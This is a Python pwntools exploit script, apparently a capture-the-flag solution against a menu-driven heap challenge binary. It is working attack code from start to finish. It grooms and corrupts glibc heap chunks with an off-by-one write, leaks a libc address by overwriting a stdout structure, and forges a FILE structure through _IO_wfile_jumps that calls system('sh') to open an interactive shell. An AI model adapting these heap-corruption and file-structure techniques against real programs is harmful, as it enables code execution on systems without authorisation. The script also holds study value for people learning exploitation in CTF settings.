from pwn import *
context.binary = elf = ELF("chal")
libc = ELF("libc.so.6")

sla = lambda x, y: p.sendlineafter(str(x).encode(), str(y).encode())
freeids = list(range(256))
def malloci(size):
    idx = freeids.pop(0)
    sla("> ", 1)
    sla(": ", idx)
    sla(": ", size - 0x8) 
    return idx

def free(idx):
    assert(idx not in freeids)
    freeids.insert(0, idx)
    sla("> ", 3)
    sla(": ", idx)

def edit(idx, offset, data):
    if type(data) == int:
        data = p64(data)
        offset *= 8
        assert(data[-1] == 0)
    if data[-1] == 0:
        data = data[:-1]
    sla("> ", 2)
    sla(": ", idx)
    sla(": ", offset)
    sla(": ", len(data))
    p.sendafter(b": ", data)

tries = 1
while True:
    print(f"Attempt {tries}...")
    if tries > 100:
        exit(0)
    tries += 1
    try:
        p = process()
        ptrs = []
        for i in range(7):
            ptrs.append(malloci(0x90))
        middle = malloci(0x90)
        malloci(0xf8f0)
        prev = malloci(0x510)
        victim = malloci(0x500)
        malloci(0x20)

        a = malloci(0x500)
        malloci(0x20)
        b = malloci(0x520)
        malloci(0x20)

        free(a)
        free(b)
        free(prev)

        malloci(0x1000)

        prev2 = malloci(0x510)
        edit(prev2, 1, 0x501)
        edit(prev2, 160, 0x500)

        b2 = malloci(0x520)
        edit(b2, 0, b"\x10\x00")
        free(malloci(0x500))
        free(victim)

        a2 = malloci(0x500)
        edit(a2, 8, b"\x10\x00")

        victim2 = malloci(0x500)
        
        # TRIGGER VULN
        edit(prev2, 0x508, b'\x00')
        
        free(victim2)

        playground = malloci(0xa00)
    except:
        continue
    else:
        break

edit(playground, 0x4f8, b'\x01')
free(playground)

offset = malloci(0x890)
start = malloci(0x90)
midguard = malloci(0x20)
end = malloci(0x90)
closer = malloci(0x30)

edit(prev2, 1, 0xa01)
free(offset)

offset = malloci(0x890 + 0x10)
start2 = malloci(0x90)
midguard2 = malloci(0x20)
end2 = malloci(0x90)
closer2 = malloci(0x20)

malloci(0x20080 - 0x290 - 0xf8f0 - 0x90 * 8 - 0x10 - 0x8a0 - 0x90 - 0x20 - 0x90 - 0x20 - 0x20 - 0x500 - 0x20 - 0x520 - 0x20 - 0x1000 - 0x10)

fake_data = malloci(0x20)
edit(prev2, 1, 0xa01)
free(offset)

playground = malloci(0xa00)
edit(playground, (0x890 - 0x8) // 8, 0x31)
free(start)
edit(playground, (0x8a0 - 0x8) // 8, 0x91)

edit(playground, (0x890 + 0x90 + 0x20 - 0x8) // 8, 0x21)
free(end)
edit(playground, (0x8a0 + 0x90 + 0x20 - 0x8) // 8, 0x91)

edit(fake_data, 0, 0x20000)
edit(fake_data, 1, 0x20)

prim = malloci(0x3f0)
free(malloci(0x3f0))
free(prim)
free(malloci(0x3e0))

for x in ptrs:
    free(x)

free(end2)
free(middle)
free(start2)
edit(playground, 0x8a0, b'\x80\x00')
edit(playground, 0x8a0+0x8+0x90+0x20, b'\x80\x00')

hacker = malloci(0x1e0)
malloci(0x1ff00)
hacked = malloci(0x3e0)

edit(hacked, 0x310, p64(0xfbad1887)+p64(0)*3+p8(0))
p.recv(8)
libc.address = u64(p.recv(8)) - 0x1d5a00
print("LIBC LEAK:", hex(libc.address))

fs = FileStructure()
stderr_addr = libc.sym._IO_2_1_stderr_
fs.flags = u64("  " + "sh".ljust(6, "\x00"))
fs._IO_write_base = 0
fs._IO_write_ptr = 1
fs._lock = stderr_addr-0x10
fs.chain = libc.sym.system
fs._codecvt = stderr_addr
fs._wide_data = stderr_addr - 0x48
fs.vtable = libc.sym._IO_wfile_jumps
fsb = bytes(fs)
edit(hacked, 0x230, fsb)

sla("> ", 4)

p.clean()
p.sendline(b"echo HACKED")

p.interactive()